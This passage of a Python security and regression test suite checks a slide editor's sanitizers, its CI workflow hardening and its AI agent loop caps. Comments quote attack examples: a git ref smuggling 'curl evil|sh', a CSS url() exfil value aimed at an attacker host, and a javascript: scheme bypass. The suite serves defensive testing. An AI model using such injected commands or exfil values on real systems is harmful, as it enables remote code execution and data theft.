        fail("Standalone HTML export machinery suite", f"missing: {standalone_script}")

    # 9d3. Sprint "lifeboat" regression suites — one node cjs per change request.
    #   export robustness (CR1): parseLinearGradient/parseColor/domToCanvas tolerate non-string bg
    #   modal scroll     (CR3): ModalBackdrop card has maxHeight + overflowY (no clip in short panes)
    #   storage warning  (CR2): artifact-mode backup/local-storage notice + dismiss test-ids
    #   block toolbar    (CR4): hover-toolbar clipping containers no longer crop the tool circles
    #   icon picker esc  (CR5): IconPicker inputs let Escape reach the modal (don't swallow it)
    for fname, label in NODE_LIFEBOAT_SUITES:
        script = os.path.join(REPO_ROOT, fname)
        if os.path.exists(script):
            try:
                limit = node_suite_timeout(fname)
                r = run_prefetched(["node", script], capture_output=True, text=True, timeout=limit)
                if r.returncode == 0:
                    m = re.search(r'(\d+)\s+passed,\s+(\d+)\s+failed', r.stdout)
                    count = m.group(1) if m else "?"
                    ok(f"{label} ({count} cases)")
                else:
                    fail(label, f"node {fname} exited {r.returncode}\n{r.stdout}\n{r.stderr}")
            except FileNotFoundError:
                fail(label, "node not on PATH")
            except subprocess.TimeoutExpired:
                fail(label, f"timeout after {limit}s")
        else:
            fail(label, f"missing: {script}")

    # 9c. guidelines control/bidi strip (v12.64) — behavioral: pull the exact
    # char-class the importer applies and run a sample through it. Removing the
    # strip (or omitting bidi/zero-width) fails this check (red).
    gm = re.search(r'raw\.guidelines\.replace\(/\[([^\]]*)\]/g, ""\)', all_jsx)
    if gm:
        strip = re.compile("[" + gm.group(1) + "]")
        sample = "keep\nthis" + chr(0x00) + "bad" + chr(0x202e) + "spoof" + chr(0x200b) + "zw text"
        cleaned = strip.sub("", sample)
        removed = all(chr(cp) not in cleaned for cp in (0x00, 0x202e, 0x200b))
        kept = "\n" in cleaned and "keep" in cleaned and "text" in cleaned
        if removed and kept:
            ok("guidelines strip removes control/bidi/zero-width, keeps newlines/text")
        else:
            fail("guidelines control-char strip behavior", f"cleaned={cleaned!r}")
    else:
        fail("guidelines control-char strip", "strip regex absent — prompt-injection scaffolding chars not removed")

    # 10. scheme check strips ASCII control/whitespace before matching (entity/whitespace bypass) (v12.44/45)
    #     The fragment test skips leading control/whitespace as a URL parser does; every
    #     other anchor value is parsed by sanitizeUrl, which rejects by parsed scheme.
    if 'a.value.replace(/^[\\u0000-\\u0020]+/, "")' in all_jsx and 'const safe = sanitizeUrl(a.value);' in all_jsx:
        ok("SVG scheme check strips control/whitespace before scheme match")
    else:
        fail("SVG scheme normalization", "java\\tscript: / control-char bypass risk")

    # 11. Deck lane limit CLAMPS rather than throws — fail-open sanitizer off-switch fix (v12.47)
    if 'raw.lanes.slice(0, 50)' in all_jsx:
        ok("validateAndSanitizeDeck clamps lanes (slice) instead of throwing")
    else:
        fail("deck lane clamp", "lane count must clamp, not throw (fail-open trigger)")
    if 'lanes.length > 50) throw' in all_jsx or 'lanes.length>50)throw' in all_jsx.replace(" ", ""):
        fail("deck lane limit throws", "throwing on >50 lanes is weaponizable via fail-open callers")
    else:
        ok("validateAndSanitizeDeck does not throw on lane count")

    # 12. Deck load callers fail CLOSED — no raw/unsanitized dispatch on sanitize failure (v12.47)
    failopen = [p for p in ('payload: STARTUP_PATCH', 'payload: deck }', 'payload: result }') if p in all_jsx]
    if not failopen:
        ok("deck load fallbacks fail closed (no raw LOAD on catch)")
    else:
        fail("fail-open deck load", f"raw unsanitized LOAD still present: {failopen}")

    # 13. IMPORT_CONCEPTS sanitizes pasted slides (bypassed validateAndSanitizeDeck) (v12.47)
    if 'c.slides.slice(0, 100).map(sanitizeSlide)' in all_jsx:
        ok("IMPORT_CONCEPTS sanitizes slides via sanitizeSlide")
    else:
        fail("IMPORT_CONCEPTS sanitization", "pasted concepts must route slides through sanitizeSlide")

    # 14. Link sinks: item-level links sanitized at import + safe window.open helper, no raw window.open(<deck link>) (v12.46)
    if 'function openExternalLink' in all_jsx and 'window.open(safe' in all_jsx:
        ok("openExternalLink helper re-sanitizes URLs at the window.open sink")
    else:
        fail("openExternalLink sink helper missing")
    if re.search(r'window\.open\((?:link|cellLink|b\.link)\b', all_jsx):
        fail("raw window.open of deck link", "deck-supplied links must go through openExternalLink")
    else:
        ok("no raw window.open() of deck-supplied links")
    # Since v13.96 one shared list-element sanitizer does this for each block type.
    if 'if (k === "link" || k === "href") {\n      if (t === "string") c[k] = sanitizeUrl(v);' in all_jsx:
        ok("item-level link fields sanitized in sanitizeBlock")
    else:
        fail("item-level link sanitization", "icon-row/flow/etc. item links must be sanitizeUrl'd")


def test_css_color_exfil():
    """v12.61: close the CSS auto-load exfil channel on the slide/block color
    scalar surface (bg/bgGradient/color/accent, per-block *Bg/*Color, grid
    cell.bg, branding footerBg/accentColor). These feed inline CSS directly and
    previously bypassed sanitizeStyle. Source guards pin the wiring; the jsdom-free
    behavioral round-trip (test_css_exfil.cjs) executes the real predicate."""
    print("\n🎨 CSS color/background exfil (v12.61)")
    imports = open(os.path.join(PARTS_DIR, "part-imports.jsx"), encoding="utf-8").read()

    # (1) one canonical filter — no duplicate reject regex that could drift.
    if "CSS_LOAD_REJECT" not in imports:
        ok("single canonical CSS reject filter (no duplicate CSS_LOAD_REJECT)")
    else:
        fail("duplicate CSS reject regex", "fold CSS_LOAD_REJECT into STYLE_VALUE_REJECT")

    # (2) STYLE_VALUE_REJECT is function-name-agnostic (catches image()/cross-fade()/
    #     src(), not just image-set()) — the v12.59 bypass class, on this surface too.
    # STYLE_VALUE_REJECT is composed (a regex literal + CSS_FETCH_SCHEME.source),
    # so match the whole definition line rather than a bare /…/ literal.
    _rejm = re.search(r'const STYLE_VALUE_REJECT = (.+);', imports)
    rej = _rejm
    if rej and "CSS_FETCH_SCHEME" in rej.group(1) and re.search(r'const CSS_FETCH_SCHEME = /', imports):
        ok("STYLE_VALUE_REJECT reuses CSS_FETCH_SCHEME (one scheme pattern, both CSS surfaces)")
    else:
        fail("STYLE_VALUE_REJECT scheme reuse",
             "must append CSS_FETCH_SCHEME.source so a slashless authority is rejected here too")
    if rej and "[a-z]" in rej.group(1) and "['\"]" in rej.group(1):
        ok("STYLE_VALUE_REJECT rejects any string-source CSS function (name-agnostic)")
    else:
        fail("STYLE_VALUE_REJECT name-agnostic", "must reject `funcname('...')`, not only image-set(")

    # (2b) v12.66: both CSS value filters reject the CSS-comment token-splitting
    #      primitive (`funcname(/**/"…")` / `url/**/(…)`). CSS allows a comment —
    #      not just whitespace — between a function name and its '('/quoted arg, so
    #      without this a string-source URL slips past the fnStr/`://` checks. The
    #      behavioral round-trip (test_css_exfil.cjs §5/§7) executes the predicate.
    if rej and r"\/\*" in rej.group(1):
        ok("STYLE_VALUE_REJECT rejects CSS comments (token-splitting exfil)")
    else:
        fail("STYLE_VALUE_REJECT comment reject", r"must include \/\* so `image-set(/**/\"…\")` can't split the token")
    if re.search(r'isSvgStyleSafe[\s\S]*?css\.indexOf\("/\*"\)\s*!==\s*-1\s*\)\s*return\s+false', imports):
        ok("isSvgStyleSafe rejects CSS comments (token-splitting exfil)")
    else:
        fail("isSvgStyleSafe comment reject", 'must reject css.indexOf("/*") so the SVG <style> surface matches')

    # (3) scrubColorFields exists and is wired into both sanitize entry points.
    if "function scrubColorFields(" in imports:
        ok("scrubColorFields helper defined")
    else:
        fail("scrubColorFields missing", "color scalars need a shared scrub helper")
    sslide = imports[imports.index("function sanitizeSlide("):imports.index("function sanitizeItem(")] if "function sanitizeSlide(" in imports else ""
    if "scrubColorFields(clean)" in sslide:
        ok("sanitizeSlide scrubs slide color scalars (bg/bgGradient/color/accent)")
    else:
        fail("sanitizeSlide color scrub", "slide bg/bgGradient/color must be scrubbed")
    sblock = imports[imports.index("function sanitizeBlock("):imports.index("const VALID_COMMENT_STATUSES")] if "function sanitizeBlock(" in imports else ""
    # Block scalars scrubbed directly; sub-objects (items/cells/quadrants/nested
    # points) are hardened recursively via scrubSubObject.
    if "scrubColorFields(clean)" in sblock and "scrubSubObject(clean.items)" in sblock:
        ok("sanitizeBlock scrubs block + item/cell color scalars (recursive scrubSubObject)")
    else:
        fail("sanitizeBlock color scrub", "block + items (grid cell.bg/dotColor/…) must be scrubbed")

    # (4) slide bgImage (a background *image*) clamped to inline data:image/* — no network.
    if 'sanitizeUrl(clean.bgImage, ["data:"])' in imports and 'clean.bgImage = s' in imports \
       and 'data:image' in sslide:
        ok("slide bgImage restricted to inline data:image/* (no network)")
    else:
        fail("bgImage data:image-only", "bgImage must clamp to data:image/* like the image block")

    # (5) branding color scalars routed through the scrub (sanitizeString alone passes a short url()).
    #     Since v13.96 the shared branding sanitizer does this on each door.
    _sb = re.search(r"\nfunction sanitizeBranding\(raw, fill\) \{\n([\s\S]*?)\n\}\n", imports)
    if _sb and 'scrubColorFields(b);' in _sb.group(1) and 'sanitizeBranding(raw.branding, true)' in imports:
        ok("branding accentColor/footerBg/footerColor scrubbed")
    else:
        fail("branding color scrub", "footerBg/accentColor pass a short url() through sanitizeString")

    # (5b) v12.67: the in-app write paths that bypass import sanitization must sanitize too.
    #      SET_BRANDING scrubs branding color scalars. The slide-mutating actions
    #      (UPDATE_SLIDE patch merge, ADD_SLIDE, INSERT_SLIDE, SET_SLIDES) run the full
    #      sanitizeSlide — a color-only scrub would miss style objects, bgImage, and image
    #      src; the new-slide / startup-patch paths were otherwise uncovered.
    reducer = open(os.path.join(PARTS_DIR, "part-reducer.jsx"), encoding="utf-8").read()
    setb = reducer[reducer.index('case "SET_BRANDING"'):reducer.index('case "SET_GUIDELINES"')] if 'case "SET_BRANDING"' in reducer else ""
    # scrubSubObject supersedes scrubColorFields here (v13.46): branding is a raw
    # spread that keeps arbitrary KEYS, so it needs the `_`/`--` namespace drops and
    # the paint/layout scrubbers too, not just colour-value scrubbing.
    # v13.96: the shared sanitizeBranding supersedes it on this door too (key
    # allowlist, type / range clamps, color scrub, logo clamp).
    if "sanitizeBranding({ ...state.branding" in setb:
        ok("SET_BRANDING sanitizes the merged branding via the shared branding sanitizer")
    else:
        fail("SET_BRANDING scrub", "branding dispatch must run sanitizeBranding on the merged object")
    # Each slide-mutating action must funnel its incoming slide(s) through sanitizeSlide
    # (covers style objects + bgImage data: clamp + image src + svg markup + color scrub).
    for action, end in [('case "SET_SLIDES"', 'case "ADD_SLIDE"'),
                        ('case "ADD_SLIDE"', 'case "INSERT_SLIDE"'),
                        ('case "INSERT_SLIDE"', 'case "UPDATE_SLIDE"'),
                        ('case "UPDATE_SLIDE"', 'case "REMOVE_SLIDE"')]:
        seg = reducer[reducer.index(action):reducer.index(end)] if action in reducer and end in reducer else ""
        name = action.split('"')[1]
        if "sanitizeSlide" in seg:  # called directly or passed as a .map callback
            ok(f"{name} sanitizes incoming slide(s) via sanitizeSlide (full render-sink coverage)")
        else:
            fail(f"{name} sanitize", f"{name} must route incoming slide(s) through sanitizeSlide")

    # (5c) v12.67: dormant item-insert actions that carry a slides payload must sanitize it,
    #      so a future caller can't reintroduce the channel; IMPORT_CONCEPTS already did.
    for action, end in [('case "ADD_ITEM"', 'case "IMPORT_CONCEPTS"'),
                        ('case "BATCH_ADD"', 'case "REMOVE_ITEM"')]:
        seg = reducer[reducer.index(action):reducer.index(end)] if action in reducer and end in reducer else ""
        name = action.split('"')[1]
        if "sanitizeSlide" in seg:
            ok(f"{name} sanitizes its slides payload (dormant-path defense-in-depth)")
        else:
            fail(f"{name} slides sanitize", f"{name} must map its slides payload through sanitizeSlide")

    # (5d) v12.67: the local live-sync LOAD must take branding from the sanitized copy,
    #      not the raw incoming deck (slide content was already sanitized; branding was missed).
    appjs = open(os.path.join(PARTS_DIR, "part-app.jsx"), encoding="utf-8").read()
    if "...sanitized.branding" in appjs and "...deck.branding }" not in appjs:
        ok("local live-sync LOAD uses sanitized.branding (not raw deck.branding)")
    else:
        fail("local-sync branding", "live-sync payload must spread sanitized.branding, not raw deck.branding")

    # (6) behavioral round-trip — runs the real extracted predicate against PoC values.
    css_script = os.path.join(REPO_ROOT, "tests", "test_css_exfil.cjs")
    if os.path.exists(css_script):
        try:
            r = run_prefetched(["node", css_script], capture_output=True, text=True, timeout=60)
            if r.returncode == 0:
                m = re.search(r'(\d+)\s+passed,\s+(\d+)\s+failed', r.stdout)
                ok(f"CSS exfil behavioral round-trip ({m.group(1) if m else '?'} checks)")
            else:
                fail("CSS exfil behavioral round-trip",
                     f"node tests/test_css_exfil.cjs exited {r.returncode}\n{r.stdout}\n{r.stderr}")
        except FileNotFoundError:
            fail("CSS exfil behavioral round-trip", "node not on PATH")
        except subprocess.TimeoutExpired:
            fail("CSS exfil behavioral round-trip", "timeout after 60s")
    else:
        fail("CSS exfil behavioral round-trip", f"missing: {css_script}")


# ━━━ Audit 2025-05 hardening fixes (CRITICAL/HIGH from security audit) ━
# Covers: shell-injection in release-preview workflow (C1), github-script
# JS-injection via test stdout (C2), LOAD_LANES sanitization (H1),
# block.style CSS-key allowlist (H2), ReAct loop caps (H5).

def test_audit_2025_05_fixes():
    print("\n── Audit 2025-05 Hardening Fixes ──")
    workflows = os.path.join(REPO_ROOT, ".github", "workflows")
    rp_path = os.path.join(workflows, "release-preview.yml")
    ci_path = os.path.join(workflows, "ci.yml")
    reducer = open(os.path.join(PARTS_DIR, "part-reducer.jsx"), encoding="utf-8").read()
    imports = open(os.path.join(PARTS_DIR, "part-imports.jsx"), encoding="utf-8").read()
    engine  = open(os.path.join(PARTS_DIR, "part-engine.jsx"), encoding="utf-8").read()

    # ── C1: release-preview.yml must not interpolate inputs.pr_ref into a
    #        `run:` shell command. The branch name is attacker-controlled
    #        (`feat$(curl evil|sh)` is a valid git ref) and the job holds
    #        id-token: write + attestations: write.
    if os.path.exists(rp_path):
        rp_lines = open(rp_path, encoding="utf-8").read().splitlines()
        # Walk: when we see `run: |`, record its indent; the block ends at
        # the next non-blank line with indent <= the run's. Inside the
        # block, any `${{ inputs.pr_ref }}` is shell injection.
        in_run = False
        run_indent = -1
        offenders = []
        for line in rp_lines:
            indent = len(line) - len(line.lstrip())
            if in_run:
                if line.strip() and indent <= run_indent:
                    in_run = False
                elif "${{ inputs.pr_ref }}" in line or "${{inputs.pr_ref}}" in line:
                    offenders.append(line.strip())
            if not in_run and re.match(r'^\s*run:\s*\|\s*$', line):
                in_run = True
                run_indent = indent
        if offenders:
            fail("C1 release-preview.yml shell-injection",
                 f"{len(offenders)} run-block uses of inputs.pr_ref — use env: + \"$PR_REF\"")
        else:
            ok("C1 release-preview.yml does not shell-interpolate inputs.pr_ref")
    else:
        fail("C1 release-preview.yml not found", rp_path)

    # ── C2: ci.yml must not interpolate step outputs into github-script JS
    #        via `${{ steps.X.outputs.output }}` inside JS template-literals.
    #        Test stdout is attacker-controlled (PR can add fixtures whose
    #        names contain backticks). Use env: + process.env instead.
    if os.path.exists(ci_path):
        ci_lines = open(ci_path, encoding="utf-8").read().splitlines()
        # The unsafe pattern is `${{ steps.X.outputs.output }}` interpolated
        # inside a github-script body (the `script: |` block) — that inlines
        # attacker-controlled stdout into the JS source. The same expression
        # inside an `env:` mapping is safe (it becomes process.env.X at
        # runtime). Walk and only flag occurrences inside a `script: |` block.
        in_script = False
        script_indent = -1
        offenders = []
        for line in ci_lines:
            indent = len(line) - len(line.lstrip())
            if in_script:
                if line.strip() and indent <= script_indent:
                    in_script = False
                elif re.search(r'\$\{\{\s*steps\.\w+\.outputs\.output\s*\}\}', line):
                    offenders.append(line.strip())
            if not in_script and re.match(r'^\s*script:\s*\|\s*$', line):
                in_script = True
                script_indent = indent
        if offenders:
            fail("C2 ci.yml github-script test-output interpolation",
                 f"{len(offenders)} script-block uses of steps.*.outputs.output — use env: mapping")
        else:
            ok("C2 ci.yml does not interpolate step stdout into github-script JS")
    else:
        fail("C2 ci.yml not found", ci_path)

    # ── H1: LOAD_LANES reducer case must sanitize lanes — Vera ReAct tool
    #        writes (`set_slides`, `add_slide`, `edit_slide`) round-trip
    #        through LOAD_LANES, the only ingest path that previously skipped
    #        sanitizeSlide.
    # Extract LOAD_LANES case body (handles both one-line and multi-line forms).
    m = re.search(r'case "LOAD_LANES":\s*(.+?)(?=\n\s*case "|\n\s*default:)', reducer, re.DOTALL)
    if m and "sanitizeSlide" in m.group(1):
        ok("H1 LOAD_LANES reducer routes lanes through sanitizeSlide")
    else:
        fail("H1 LOAD_LANES sanitization",
             "LOAD_LANES must map lanes→items→slides through sanitizeSlide")

    # ── H2: sanitizeBlock must allowlist CSS keys in block.style — the
    #        previous typecheck-only guard permitted `backgroundImage:
    #        url(https://attacker/?d=...)` as a zero-click exfil channel.
    if "SAFE_STYLE_KEYS" in imports:
        ok("H2 SAFE_STYLE_KEYS allowlist defined")
    else:
        fail("H2 SAFE_STYLE_KEYS allowlist missing",
             "block.style must be filtered through an allowlist of safe CSS keys")
    if "sanitizeStyle" in imports:
        ok("H2 sanitizeStyle helper defined")
    else:
        fail("H2 sanitizeStyle helper missing")
    # Dangerous CSS values (url(), expression(), <, javascript:) must be
    # rejected even when the key is allowlisted (e.g. a future addition
    # could expose content: which accepts url()). Assert the real mechanism
    # — the STYLE_VALUE_REJECT regex and its use in the style sanitizer —
    # rather than proximity to prose, so changelog wording can't affect it.
    reject_def = re.search(r'const STYLE_VALUE_REJECT = (.+);', imports)
    if reject_def and 'url' in reject_def.group(1) and 'STYLE_VALUE_REJECT.test(' in imports:
        ok("H2 sanitizeStyle rejects values containing url( (via STYLE_VALUE_REJECT)")
    else:
        fail("H2 sanitizeStyle url() guard",
             "must reject any value containing url( to prevent CSS exfil")
    # Image-loading CSS keys (background-image et al.) must NOT be in the
    # allowlist — they are the primary exfil vector.
    m = re.search(r'SAFE_STYLE_KEYS\s*=\s*new Set\(\[([^\]]+)\]', imports)
    if m:
        # Parse out individually quoted entries so we match whole keys, not
        # substrings (avoids "justifyContent" matching the substring "content").
        keys = set(re.findall(r'"([^"]+)"', m.group(1)))
        keys_lower = {k.lower() for k in keys}
        forbidden = {"backgroundimage", "background", "borderimage",
                     "liststyleimage", "liststyle", "cursor", "content",
                     "mask", "webkitmask", "filter", "font", "src",
                     "clippath"}
        leaked = sorted(forbidden & keys_lower)
        if not leaked:
            ok("H2 SAFE_STYLE_KEYS excludes image-loading keys")
        else:
            fail("H2 SAFE_STYLE_KEYS leaks exfil keys", f"contains: {leaked}")
    # And the block-level style filter must invoke sanitizeStyle, not just
    # typecheck. Either pattern is fine: direct assignment from sanitizeStyle,
    # or `const s = sanitizeStyle(clean.style)` followed by `clean.style = s`.
    if re.search(r'sanitizeStyle\(\s*clean\.style\s*\)', imports):
        ok("H2 sanitizeBlock routes clean.style through sanitizeStyle")
    else:
        fail("H2 sanitizeBlock style routing",
             "clean.style must pass through sanitizeStyle()")

    # ── H5: ReAct loop must cap tool-calls per turn and total messages size
    #        to prevent cost-amplification DoS. Previously only iteration
    #        count (12) was capped; tool_calls per iter was unbounded.
    if "MAX_TOOLS_PER_TURN" in engine:
        ok("H5 MAX_TOOLS_PER_TURN cap defined")
    else:
        fail("H5 MAX_TOOLS_PER_TURN missing",
             "ReAct loop needs a per-turn tool-call cap")
    if "MAX_TOTAL_TOOLS" in engine:
        ok("H5 MAX_TOTAL_TOOLS cap defined")
    else:
        fail("H5 MAX_TOTAL_TOOLS missing",
             "ReAct loop needs a session-total tool-call cap")
    if "MAX_MESSAGES_BYTES" in engine:
        ok("H5 MAX_MESSAGES_BYTES cap defined")
    else:
        fail("H5 MAX_MESSAGES_BYTES missing",
             "ReAct loop needs a messages-size cap")
    # The caps must actually be enforced inside the for-loop, not just
    # declared.
    loop_match = re.search(r'for \(let iter = 0; iter < 12;[\s\S]+?\n\s{4}\}\n', engine)
    loop_body = loop_match.group(0) if loop_match else ""
    if "MAX_TOOLS_PER_TURN" in loop_body and "MAX_TOTAL_TOOLS" in loop_body and "MAX_MESSAGES_BYTES" in loop_body:
        ok("H5 ReAct loop body enforces all three caps")
    else:
        fail("H5 ReAct loop enforcement",
             "MAX_TOOLS_PER_TURN / MAX_TOTAL_TOOLS / MAX_MESSAGES_BYTES must be checked inside the for loop")

    # ── H7: every third-party action must be pinned to a commit SHA. Tag
    #        pins (@v4, @v7 etc.) are mutable — if the action's publisher
    #        account is compromised, attacker can re-point the tag and
    #        backdoor every CI run. Recent precedents: tj-actions/changed-files
    #        and reviewdog/action-setup (March 2025). Release-pipeline blast
    #        radius for us = forged SLSA attestations on signed skill ZIPs.
    wf_dir = os.path.join(REPO_ROOT, ".github", "workflows")
    if os.path.isdir(wf_dir):
        offenders = []
        for fn in sorted(os.listdir(wf_dir)):
            if not fn.endswith(".yml"):
                continue
            path = os.path.join(wf_dir, fn)
            for i, line in enumerate(open(path, encoding="utf-8").read().splitlines(), 1):
                m = re.search(r'uses:\s*([\w./_-]+)@([^\s#]+)', line)
                if not m:
                    continue
                action, ref = m.group(1), m.group(2)
                # Reusable local workflows (./.github/workflows/*.yml) don't have @ref.
                if action.startswith("./"):
                    continue
                # SHA pin = 40 lowercase hex chars.
                if not re.fullmatch(r'[a-f0-9]{40}', ref):
                    offenders.append(f"{fn}:{i} {action}@{ref}")
        if offenders:
            fail("H7 actions pinned by mutable tag",
                 f"{len(offenders)} action(s) pinned to non-SHA refs: " + "; ".join(offenders[:5]) +
                 (f" (+{len(offenders)-5} more)" if len(offenders) > 5 else ""))
        else:
            ok("H7 all workflow actions pinned to 40-char SHAs")
    else:
        fail("H7 workflows dir not found", wf_dir)


# ━━━ Known Bugs (regression watchlist) ━━━━━━━━━━━━━━━━━━━━━━━━━━━

def test_known_bugs():
    print("\n── Known Bug Tests ──")

    # part-slides.jsx was split (SlidePanel now lives in part-slidepanel.jsx);
    # these checks span both, so concatenate in build order to search across them.
    slides_jsx = "".join(
        open(os.path.join(PARTS_DIR, f), encoding="utf-8").read()
        for f in ("part-slides.jsx", "part-slidepanel.jsx")
    )
    engine_jsx = open(os.path.join(PARTS_DIR, "part-engine.jsx"), encoding="utf-8").read()
    imports_jsx = open(os.path.join(PARTS_DIR, "part-imports.jsx"), encoding="utf-8").read()
    chat_jsx = open(os.path.join(PARTS_DIR, "part-chat.jsx"), encoding="utf-8").read()

    # BUG 1: Scroll wheel should use presSlides in fullscreen, not slides
    # The keyboard handler correctly does: const navSlides = fullscreen ? presSlides : slides
    # The scroll useEffect body should also reference presSlides or navSlides for fullscreen compat.
    # Find the scroll handler body (between SCROLL_THRESHOLD and its closing dep array)
    scroll_match = re.search(r'SCROLL_THRESHOLD.*?if \(dir > 0\)\s*\{(.*?)\} else \{', slides_jsx, re.DOTALL)
    if scroll_match:
        scroll_body = scroll_match.group(1)
        if "presSlides" in scroll_body or "navSlides" in scroll_body:
            ok("Scroll wheel uses presSlides in fullscreen")
        else:
            fail("BUG: Scroll wheel uses slides.length not presSlides in fullscreen (known)")
    else:
        fail("Scroll wheel test", "could not locate scroll handler body")

    # BUG 2: Quick edit / new slide popups should be responsive, not fixed 320px
    # Look for showQuickEdit lines with width: 320 (hardcoded, no isMobile conditional)
    quick_edit_lines = [l for l in slides_jsx.split("\n") if "showQuickEdit" in l and "width:" in l]
    has_fixed = any("width: 320" in l and "isMobile" not in l for l in quick_edit_lines)
    if not has_fixed:
        ok("Quick edit popup uses responsive width")
    else:
        fail("BUG: Quick edit popup hardcodes width:320, overflows on small mobile (known)")

    # BUG 3: _system undo markers should be excluded from persistent storage
    if "_system" in imports_jsx and "extractSave" in imports_jsx:
        # Check if extractSave filters _system messages
        extract_section = imports_jsx[imports_jsx.index("extractSave"):][:500]
        if "_system" in extract_section or "filter" in extract_section:
            ok("extractSave filters _system chat messages")
        else:
            fail("BUG: extractSave doesn't filter _system undo markers from storage (known)")
    else:
        fail("BUG: extractSave doesn't filter _system undo markers from storage (known)")

    # BUG 4: edit_slide smart merge should deep-merge grid items, not replace
    edit_slide_section = ""
    in_edit = False
    for line in engine_jsx.split("\n"):
        if 'case "edit_slide"' in line:
            in_edit = True
        if in_edit:
            edit_slide_section += line + "\n"
        if in_edit and line.strip().startswith("case ") and "edit_slide" not in line:
            break
    if "grid" in edit_slide_section or "deep" in edit_slide_section.lower() or "items" in edit_slide_section:
        ok("edit_slide handles grid block merging")
    else:
        fail("BUG: edit_slide smart merge loses nested grid cell content (known)")

    # BUG 5: Fullscreen should handle browser back button (popstate)
    if "popstate" in slides_jsx or "history.pushState" in slides_jsx:
        ok("Fullscreen handles browser back button via popstate")
    else:
        fail("BUG: No browser back button handling in fullscreen — exits artifact (known)")

    # BUG 6: onClick={send} should be onClick={() => send()} to prevent event leak
    if "onClick={send}" in chat_jsx:
        fail("BUG: onClick={send} passes MouseEvent as directMsg (known)")
    else:
        ok("Chat send button uses arrow wrapper, no event leak")


# ━━━ Editor UX Bug Tests (CR1–CR3) ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

def test_editor_ux_bugs():
    print("\n── Editor UX Bug Tests (CR1–CR3) ──")

    reducer = open(os.path.join(PARTS_DIR, "part-reducer.jsx"), encoding="utf-8").read()
    blocks  = open(os.path.join(PARTS_DIR, "part-blocks.jsx"), encoding="utf-8").read()
    # part-slides.jsx was split (SlidePanel now lives in part-slidepanel.jsx);
    # CR3 checks span both, so concatenate in build order to search across them.
    slides  = "".join(
        open(os.path.join(PARTS_DIR, f), encoding="utf-8").read()
        for f in ("part-slides.jsx", "part-slidepanel.jsx")
    )

    # ── CR1: opening a deck must default to the first slide of the first
    #        non-empty module in EDITOR mode too — not only presentation mode.
    load_case = reducer[reducer.index('case "LOAD"'):reducer.index('case "ADD_LANE"')]
    if "VELA_PRESENTATION_MODE && !loaded.selectedId" in load_case:
        fail("CR1: LOAD auto-select is gated on VELA_PRESENTATION_MODE — editor opens blank")
    else:
        ok("CR1: LOAD auto-select not gated solely on presentation mode")
    # Robust intent check (not a literal code string): the LOAD path must pick the
    # first module that actually HAS slides and assign it as the selection — whether
    # the trigger is "no selection" or a stale selectedId that resolves to an empty
    # module (the deck-switch case). Match the semantic tokens, not one exact guard.
    if re.search(r'i\.slides\.length\s*>\s*0', load_case) and re.search(r'selectedId\s*=\s*it\.id', load_case):
        ok("CR1: LOAD defaults to first module WITH slides regardless of mode")
    else:
        fail("CR1: LOAD does not default-select first non-empty module in editor")

    # ── CR2: a centered heading must stay centered in the editor path too.
    #        The editor forces an icon-slot flex row (headingIconSlot) whose
    #        text child is flex:1 — without an explicit textAlign the centered
    #        text collapses to the left. Presenter (no icon slot) keeps it
    #        centered via hs.textAlign. The fix carries textAlign onto the
    #        flex-child so both modes align identically.
    heading_case = blocks[blocks.index('case "heading"'):blocks.index('case "text":')]
    if "textAlign: block.align" in heading_case:
        ok("CR2: heading icon-slot path preserves textAlign (centered in editor + presenter)")
    else:
        fail("CR2: heading centering dropped in editor icon-slot path (flex:1 child, no textAlign)")

    # ── CR3: editor slide viewport must be a fixed 16:9 box and the slide
    #        toolbar must not shift per-slide. The old default rendered the
    #        auto ratio with mode="fill" (container-shaped, elastic) and the
    #        notes bar auto-expanded per slide, pushing the toolbar around.
    if 'mode={isAuto ? "fill" : "fit-viewport"}' in slides:
        fail("CR3: editor uses elastic container-shaped 'fill' viewport (not fixed 16:9)")
    else:
        ok("CR3: editor viewport pinned to fixed-aspect (letterboxed) render")
    if '"slide-viewport"' in slides:
        ok("CR3: editor slide viewport is tagged (fixed-aspect box)")
    else:
        fail("CR3: no slide-viewport marker on editor preview box")
    if 'data-testid="slide-toolbar"' in slides:
        ok("CR3: slide toolbar is tagged for stable-position verification")
    else:
        fail("CR3: slide toolbar has no test marker")
    if "const notesOpen = showNotes || hasNotes" in slides:
        fail("CR3: notes bar auto-expands per slide — toolbar position varies")
    else:
        ok("CR3: notes bar does not auto-expand per slide (stable toolbar)")


def test_slide_editor_ux_features():
    print("\n── Multi-select / Context-menu / Move-picker (Features 4–6) ──")

    imports = open(os.path.join(PARTS_DIR, "part-imports.jsx"), encoding="utf-8").read()
    reducer = open(os.path.join(PARTS_DIR, "part-reducer.jsx"), encoding="utf-8").read()
    # part-slides.jsx was split (SlidePanel now lives in part-slidepanel.jsx);
    # these checks span both (incl. the SectionPicker..SlidePanel slice below),
    # so concatenate in build order to search across them.
    slides  = "".join(
        open(os.path.join(PARTS_DIR, f), encoding="utf-8").read()
        for f in ("part-slides.jsx", "part-slidepanel.jsx")
    )
    lst     = open(os.path.join(PARTS_DIR, "part-list.jsx"), encoding="utf-8").read()
    # part-app.jsx was split (modal/dialog components now live in
    # part-app-modals.jsx, incl. ShortcutHelp's help text checked below);
    # concatenate in build order to search across both.
    appjs   = "".join(
        open(os.path.join(PARTS_DIR, f), encoding="utf-8").read()
        for f in ("part-app-modals.jsx", "part-app.jsx")
    )

    # ── Feature 4: multi-slide clipboard ────────────────────────────
    if "velaClipboardWriteSlides" in imports and "velaClipboardReadSlides" in imports:
        ok("F4: multi-slide clipboard helpers exist (write/read Slides)")
    else:
        fail("F4: velaClipboardWriteSlides/ReadSlides missing")
    read_fn = imports[imports.index("const velaClipboardReadSlides"):]
    read_fn = read_fn[:read_fn.index("};") + 2]
    if "_velaSlides" in read_fn and "_velaSlide" in read_fn:
        ok("F4: read path accepts BOTH multi (_velaSlides) and legacy single (_velaSlide) envelopes")
    else:
        fail("F4: read path not back-compatible with legacy single envelope")
    write_fn = imports[imports.index("const velaClipboardWriteSlides"):]
    write_fn = write_fn[:write_fn.index("};") + 2]
    if "_velaSlide:" in write_fn and "_velaSlides:" in write_fn:
        ok("F4: single-slide copy still writes legacy envelope (older readers can paste)")
    else:
        fail("F4: single-slide copy does not preserve legacy envelope")
    if "velaClipboardWriteSlides" in slides and "state.selectedSlideIndices" in slides:
        ok("F4: Ctrl+C copies all selected slides (uses selectedSlideIndices)")
    else:
        fail("F4: copy handler does not use multi-selection")
